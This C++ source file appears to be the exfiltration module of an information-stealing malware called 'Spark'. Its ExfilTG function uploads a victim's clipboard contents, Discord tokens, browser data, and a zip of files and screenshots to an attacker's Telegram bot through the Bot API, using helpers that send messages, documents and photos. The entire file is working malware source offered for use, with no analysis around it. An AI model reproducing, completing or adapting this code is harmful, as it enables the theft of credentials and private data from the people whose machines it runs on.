#include "telegram.h"
#include "report.h"
#include "../net/http.h"
#include "../net/multipart.h"
#include "../config.h"
#include "../utils/str.h"
#include <iostream>

namespace {
const char* kBoundary = "----SparkBoundaryTG1234";
const size_t kTgMax = 4000;

bool TgSendMsg(const std::string& text) {
    std::wstring url = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendMessage");
    for (auto& c : Chunk(text, kTgMax)) {
        std::string body = "{\"chat_id\":\"" + JsonEscape(TG_CHAT) + "\",\"text\":\""
                         + JsonEscape(c) + "\",\"disable_web_page_preview\":true}";
        std::string resp;
        if (!HttpPostJson(url, body, resp)) return false;
    }
    return true;
}

bool TgSendDoc(const std::string& filename, const std::string& caption,
               const std::string& fileBytes) {
    std::wstring url = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendDocument");
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    MpAddText(body, kBoundary, "caption", caption);
    MpAddFile(body, kBoundary, "document", filename, "application/octet-stream",
              (const uint8_t*)fileBytes.data(), fileBytes.size());
    MpEnd(body, kBoundary);
    std::string resp;
    return HttpPostMultipart(url, body, kBoundary, resp);
}


bool TgSendPhoto(const std::vector<uint8_t>& png, const std::string& fname) {
    std::wstring url = Utf8ToWide("https://api.telegram.org/bot" + TG_TOKEN + "/sendPhoto");
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    MpAddFile(body, kBoundary, "photo", fname, "image/png", png.data(), png.size());
    MpEnd(body, kBoundary);
    std::string resp;
    return HttpPostMultipart(url, body, kBoundary, resp);
}
}

void ExfilTG(const std::string& spark, const std::string& clip,
             const std::vector<Shot>& shots, const std::string& host,
             const std::vector<DiscordHit>& hits, const BrowserOut& brow,
             const Package& pkg) {
    (void)shots;
    (void)host;
    if (TgSendMsg(spark)) std::cout << "[tg] spark report sent\n";
    else std::cout << "[tg] report error\n";

    if (TgSendMsg(BuildClip(clip))) std::cout << "[tg] clipboard summary sent\n";
    else std::cout << "[tg] clipboard error\n";

    if (TgSendMsg(BuildTokenMsg(hits))) std::cout << "[tg] tokens sent\n";
    else std::cout << "[tg] token error\n";

    if (TgSendMsg(BuildBrowserMsg(brow))) std::cout << "[tg] browsers summary sent\n";
    else std::cout << "[tg] browser summary error\n";
    // Un solo zip final: [usuario].zip (txts y screenshots van dentro)
    std::string cap = pkg.zipName + " (" + std::to_string(pkg.data.size() / 1024) + " KB)";
    std::string raw((const char*)pkg.data.data(), pkg.data.size());
    if (TgSendDoc(pkg.zipName, cap, raw)) std::cout << "[tg] zip " << pkg.zipName << " sent\n";
    else std::cout << "[tg] zip error\n";
}
